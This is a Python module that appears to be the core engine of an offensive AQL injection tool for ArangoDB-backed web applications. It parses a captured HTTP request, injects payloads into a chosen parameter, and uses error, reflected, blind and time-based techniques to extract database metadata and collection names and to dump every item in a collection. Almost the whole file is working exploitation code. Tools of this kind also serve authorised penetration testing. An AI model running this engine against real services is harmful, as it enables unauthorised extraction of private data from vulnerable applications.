"""Engine for handling HTTP requests and AQL injection exploitation."""

import logging
import re
import time
import requests
from typing import Dict, Optional


from . import payloads
from .encoders import Decoder, Encoder
from .extractors import get_extraction_method

logger = logging.getLogger(__name__)


class RequestFile:
    """Parse and represent an HTTP request from a file."""

    def __init__(self, content: str):
        """Parse HTTP request from file content.
        
        Args:
            content: Raw HTTP request text with headers and body
            
        Raises:
            ValueError: If request format is invalid
        """
        lines = content.split('\n')
        if not lines:
            raise ValueError("Empty request file")
        
        # Parse request line: METHOD PATH HTTP_VERSION
        request_line = lines[0].strip()
        parts = request_line.split()
        if len(parts) < 2:
            raise ValueError(f"Invalid request line: {request_line}")
        
        self.method = parts[0].upper()
        self.path = parts[1]
        self.headers = {}
        self.body = ""
        self.injection_point = None
        
        # Parse headers until blank line
        header_end = 1
        for i in range(1, len(lines)):
            line = lines[i]
            if line.strip() == "":
                header_end = i + 1
                break
            if ':' in line:
                key, value = line.split(':', 1)
                self.headers[key.strip()] = value.strip()
        
        # Everything after blank line is body
        if header_end < len(lines):
            self.body = '\n'.join(lines[header_end:])
       
    
    def get_full_url(self, base_url: str) -> str:
        """Get the full URL by combining base URL with path.
        
        Args:
            base_url: Base URL (scheme + host)
            
        Returns:
            str: Full URL
        """
        return base_url.rstrip('/') + self.path


class InjectionEngine:
    """
    Engine for testing and exploiting AQL injection vulnerabilities.
    """
    
    def __init__(
        self,
        request_file: RequestFile,
        base_url: Optional[str] = None,
        verify_ssl: bool = True,
        verbose: bool = False,
        payload_prefix: str = "",
        payload_suffix: str = "",
        extraction_technique: str = "error",
        input_encoding: str = "json",
        output_encoding: str = "json",
        proxy: Optional[str] = None,
        string_true: Optional[str] = None,
        string_false: Optional[str] = None,
        delay: float = 1.0
    ):
        """
        Initialize the injection engine.
        
        Args:
            request_file: Parsed HTTP request file
            base_url: Base URL to use (overrides host from request if provided)
            verify_ssl: Whether to verify SSL certificates
            verbose: Enable verbose logging
            payload_prefix: String to prepend before AQL payload
            payload_suffix: String to append after AQL payload
            extraction_technique: Extraction technique (error, reflected, blind, time)
            input_encoding: Encoding format for payloads (json, urlencoded, plaintext). Defaults to json.
            output_encoding: Encoding format for responses (json, plaintext, html). Defaults to json.
            proxy: HTTP/HTTPS proxy URL (e.g., http://127.0.0.1:8080)
            string_true: String to match when query evaluates to True (blind extraction)
            string_false: String to match when query evaluates to False (blind extraction)
            delay: Delay in seconds for time-based extraction (default: 1.0)
        """
        self.request_file = request_file
        self.base_url = base_url
        self.verify_ssl = verify_ssl
        self.verbose = verbose
        self.payload_prefix = payload_prefix
        self.payload_suffix = payload_suffix
        self.extraction_technique = extraction_technique
        self.input_encoding = input_encoding
        self.output_encoding = output_encoding
        self.proxy = proxy
        self.string_true = string_true
        self.string_false = string_false
        self.delay = delay
        
        if verbose:
            logging.basicConfig(level=logging.DEBUG)
    
    @staticmethod
    def _decode_output(text: str, encoding: str) -> str:
        """Decode output text based on specified encoding.
        
        Args:
            text: Text to decode
            encoding: Encoding type (plaintext, json, html)
            
        Returns:
            str: Decoded text
        """
        return Decoder.decode(text, encoding)

    def validate_encoding(self, injection_param: str) -> bool:
        """Validate output encoding by extracting a canary payload.
        
        For non-blind techniques, extract a known payload and validate it matches.
        This ensures the encoding configuration is correct.
        
        Args:
            injection_param: Parameter name containing the injection point
            
        Returns:
            bool: True if encoding is valid or technique is blind/time-based, False otherwise
        """
        # Skip validation for blind and time-based extraction (they don't use output encoding)
        if self.extraction_technique in ["blind", "time"]:
            return True
        
        # The canary payload is an AQL expression
        canary_payload = payloads.get_canary_test_payload()

        # The expected value is the evaluated string literal
        expected = payloads.get_expected_canary_string()

        # Extract the canary payload
        extracted = self._extract_payload(canary_payload, injection_param)
        
        if not extracted:
            logger.warning("Could not extract canary payload - encoding validation skipped")
            return True
        
        # Decode the extracted value using the configured encoding
        decoded = self._decode_output(extracted, self.output_encoding)
                
        # Check for exact match
        if decoded.strip() == expected.strip():
            if self.verbose:
                logger.info(f"Encoding validated: {self.output_encoding}")
            return True
               
        # No match found
        logger.warning(
            f"Encoding mismatch detected!\n"
            f"  Expected: {repr(expected)}\n"
            f"  Got:      {repr(decoded)}\n"
            f"  Raw extracted: {repr(extracted)}\n"
            f"  Current encoding: {self.output_encoding}\n"
            f"  Try different --output-encoding (plaintext, json, html)"
        )
        return False

    
    def inject(self, payload: str, injection_param: str) -> Optional[str]:
        """Execute an injection attack.
        
        Args:
            payload: AQL payload to inject
            injection_param: Parameter name where to inject the payload
            
        Returns:
            For time-based extraction: Elapsed time in seconds
            For other techniques: Response content or None if request failed
        """
        try:
            # Apply prefix and suffix to the payload
            full_payload = f"{self.payload_prefix}{payload}{self.payload_suffix}"
            
            # Apply INPUT ENCODING to the payload (independent of HTTP method)
            # This encodes the payload value itself before insertion into the request
            encoded_payload = Encoder.encode(full_payload, self.input_encoding)
            
            url = self.request_file.get_full_url(self.base_url) if self.base_url else self.request_file.path
            headers = self.request_file.headers.copy()
            body = self.request_file.body
            
            # Determine where the parameter appears (query string or body)
            placeholder = f"${injection_param}"
            
            # Check if parameter is in URL (query string)
            if placeholder in url or (f"{injection_param}=" in url):
                # Inject into query string
                if placeholder in url:
                    # Replace the placeholder with the encoded payload
                    url = url.replace(placeholder, encoded_payload)
                else:
                    # Check if parameter already exists in URL (e.g., username=user1)
                    param_pattern = rf"([?&]{injection_param}=)[^&]*"
                    if re.search(param_pattern, url):
                        # Replace existing parameter value
                        url = re.sub(param_pattern, rf"\1{encoded_payload}", url)
                    else:
                        # Add as new query parameter
                        separator = '&' if '?' in url else '?'
                        url = f"{url}{separator}{injection_param}={encoded_payload}"
            
            # Check if parameter is in body
            if placeholder in body or (f"{injection_param}=" in body):
                # Inject into body
                placeholder = f"${injection_param}"
                
                # Check if this is JSON body
                if self.input_encoding == "json":
                    # encoded_payload is already a JSON string (with quotes and escaping)
                    body = body.replace(f'"{placeholder}"', encoded_payload)
                else:
                    # Non-JSON body - simple replacement
                    body = body.replace(placeholder, encoded_payload)
            
            proxies = {"http": self.proxy, "https": self.proxy} if self.proxy else None
            
            # Measure elapsed time for time-based extraction
            start_time = time.time()
            
            response = requests.request(
                method=self.request_file.method,
                url=url,
                headers=headers,
                data=body if body else None,
                verify=self.verify_ssl,
                proxies=proxies,
                timeout=10
            )
            
            elapsed_time = time.time() - start_time
            
            if self.verbose:
                logger.debug(f"Status: {response.status_code}")
                logger.debug(f"Response: {response.text[:500]}")
                logger.debug(f"Elapsed time: {elapsed_time:.2f}s")
            
            # For time-based extraction, return elapsed_time
            if self.extraction_technique == "time":
                return str(elapsed_time)
            else:
                # For other techniques, return just the response text
                return response.text
        except Exception as e:
            logger.error(f"Error during injection: {e}")
            return None
    
    def _extract_payload(self, payload: str, injection_param: str) -> Optional[str]:
        """Helper method to extract a payload using the current extraction technique.
        
        Args:
            payload: AQL payload to extract
            injection_param: Parameter name containing the injection point
            
        Returns:
            Optional[str]: Extracted value or None (with output decoding applied)
        """
        extraction_method = get_extraction_method(
            self.extraction_technique,
            string_true=self.string_true,
            string_false=self.string_false,
            injection_engine=self,
            delay=self.delay
        )
        
        # For blind extraction (including time-based), extract the full string
        if self.extraction_technique in ["blind", "time"]:
            from .extractors.blind import BlindBasedExtraction
            from .extractors.time_based import TimeBasedExtraction

            # Check if it's time-based or regular blind
            if isinstance(extraction_method, TimeBasedExtraction):
                # Time-based extraction
                blind_method = extraction_method
            else:
                # Regular blind extraction
                blind_method = extraction_method if isinstance(extraction_method, BlindBasedExtraction) else None
            
            if blind_method:
                try:
                    return blind_method.extract_string(payload, injection_param)
                except Exception as e:
                    logger.error(f"Failed to extract payload: {e}")
                    return None
        else:
            # For error-based and reflected extraction
            try:
                wrapped_payload = extraction_method.wrap_payload(payload)
                response = self.inject(wrapped_payload, injection_param)
                
                if response:
                    extracted_value = extraction_method.extract_result(response)
                    extracted_str = extracted_value if extracted_value else response.strip()
                    
                    # Apply output decoding based on the configured encoding
                    decoded = self._decode_output(extracted_str, self.output_encoding)
                    return decoded
            except Exception as e:
                logger.error(f"Failed to extract payload: {e}")
        
        return None
    
    
    def _extract_numeric_payload(self, payload: str, injection_param: str) -> Optional[int]:
        """Helper method to extract a numeric value using the current extraction technique.
        
        Args:
            payload: AQL payload that returns a numeric value
            injection_param: Parameter name containing the injection point
            
        Returns:
            Optional[int]: Extracted numeric value or None
        """
        extraction_method = get_extraction_method(
            self.extraction_technique,
            string_true=self.string_true,
            string_false=self.string_false,
            injection_engine=self,
            delay=self.delay
        )
        
        # For blind extraction, use numeric extraction
        if self.extraction_technique in ["blind", "time"]:
            from .extractors.blind import BlindBasedExtraction
            from .extractors.time_based import TimeBasedExtraction

            # Check if it's time-based or regular blind
            if isinstance(extraction_method, TimeBasedExtraction):
                blind_method = extraction_method
            else:
                blind_method = extraction_method if isinstance(extraction_method, BlindBasedExtraction) else None
            
            if blind_method:
                try:
                    return blind_method.determine_numeric_value(payload, injection_param, min_value=0, max_value=1000000)
                except Exception as e:
                    logger.error(f"Failed to extract numeric payload: {e}")
                    return None
        else:
            # For error-based and reflected extraction
            try:
                wrapped_payload = extraction_method.wrap_payload(payload)
                response = self.inject(wrapped_payload, injection_param)
                
                if response:
                    extracted_value = extraction_method.extract_result(response)
                    if extracted_value:
                        try:
                            return int(extracted_value.strip())
                        except ValueError:
                            logger.error(f"Could not parse numeric value: {extracted_value}")
            except Exception as e:
                logger.error(f"Failed to extract numeric payload: {e}")
        
        return None
    
    def extract_metadata(self, injection_param: str) -> Dict[str, str]:
        """Extract database metadata using the specified extraction technique.
        
        Args:
            injection_param: Parameter name containing the injection point
            
        Returns:
            dict: Mapping of metadata type to extracted value
        """       
        metadata = {}
        payload_map = payloads.get_db_info_payloads()
        
        for metadata_type, payload in payload_map.items():
            extracted_value = self._extract_payload(payload, injection_param)
            metadata[metadata_type] = extracted_value if extracted_value else "ERROR"
            
            if self.verbose and extracted_value:
                logger.info(f"Extracted {metadata_type}: {extracted_value[:100]}")
        
        return metadata
    
    def extract_collection_names(self, injection_param: str) -> list:
        """Extract all collection names from the database.
        
        Args:
            injection_param: Parameter name containing the injection point
            
        Returns:
            list: List of collection names
        """        
        payload = payloads.get_collection_names_payload()
        collections_str = self._extract_payload(payload, injection_param)
        
        if collections_str:
            # Split by "/" separator (collection names cannot contain "/")
            return [c.strip() for c in collections_str.split("/") if c.strip()]
        
        return []
    
    def count_collection_items(self, collection_name: str, injection_param: str) -> Optional[int]:
        """Count items in a collection.
        
        Args:
            collection_name: Name of the collection
            injection_param: Parameter name containing the injection point
            
        Returns:
            Optional[int]: Number of items or None
        """       
        payload = payloads.get_collection_items_count_payload(collection_name)
        return self._extract_numeric_payload(payload, injection_param)
    
    def dump_collection_items(self, collection_name: str, injection_param: str, start: Optional[int] = None, stop: Optional[int] = None) -> list:
        """Dump items from a collection.
        
        Args:
            collection_name: Name of the collection
            injection_param: Parameter name containing the injection point
            start: Start position (0-based), defaults to 0
            stop: Stop position (inclusive), defaults to last item
            
        Returns:
            list: List of items
        """
        # First, determine the number of items if needed
        count = self.count_collection_items(collection_name, injection_param)
        if count is None or count == 0:
            logger.error(f"Could not determine item count for collection {collection_name}")
            return []
        
        # Default start and stop values
        start_pos = start if start is not None else 0
        stop_pos = stop if stop is not None else count - 1
        
        # Validate ranges
        if start_pos < 0:
            start_pos = 0
        if stop_pos >= count:
            stop_pos = count - 1
        if start_pos > stop_pos:
            logger.error(f"Invalid range: start ({start_pos}) > stop ({stop_pos})")
            return []
        
        logger.info(f"Dumping items {start_pos} to {stop_pos} from collection '{collection_name}' ({count} total items)")
        
        items = []
        for i in range(start_pos, stop_pos + 1):
            payload = payloads.get_item_from_collection_payload(collection_name, i)
            item = self._extract_payload(payload, injection_param)
            if item:
                items.append(item)
                if self.verbose:
                    logger.info(f"Item {i}: {item[:100]}")
        
        return items

    @staticmethod
    def unescape_json_string(s: str) -> str:
        """Unescape a JSON string that may come from database results.
        
        AQL TO_STRING() function returns JSON-escaped strings like:
        ["{\"_key\":\"123\", ...}"]
        
        This method unescapes them to clean JSON:
        {"_key":"123", ...}
        
        Args:
            s: The potentially escaped JSON string
            
        Returns:
            str: The clean JSON string
        """
        import codecs
        import json
        
        try:
            # Strategy 1: Try to parse as JSON first (handles ["{...}"] or plain JSON)
            try:
                parsed = json.loads(s)
                
                # If it's a list with one string element, extract that string
                if isinstance(parsed, list) and len(parsed) == 1:
                    s = parsed[0]
                    # Now recursively process the extracted string
                    return InjectionEngine.unescape_json_string(s)
                
                # If it's already a dict or other JSON object, return formatted
                if isinstance(parsed, (dict, list)):
                    return json.dumps(parsed, indent=2)
                
                # If it's a string, it might be a JSON string that needs unescaping
                if isinstance(parsed, str):
                    return InjectionEngine.unescape_json_string(parsed)
                
                return str(parsed)
            except (ValueError, TypeError):
                pass
            
            # Strategy 2: Try to decode escape sequences and then parse
            try:
                decoded = codecs.decode(s, 'unicode_escape')
                parsed = json.loads(decoded)
                if isinstance(parsed, (dict, list)):
                    return json.dumps(parsed, indent=2)
                return str(parsed)
            except Exception:
                pass
            
            # Strategy 3: Return as-is if all else fails
            return s
        except Exception:
            return s
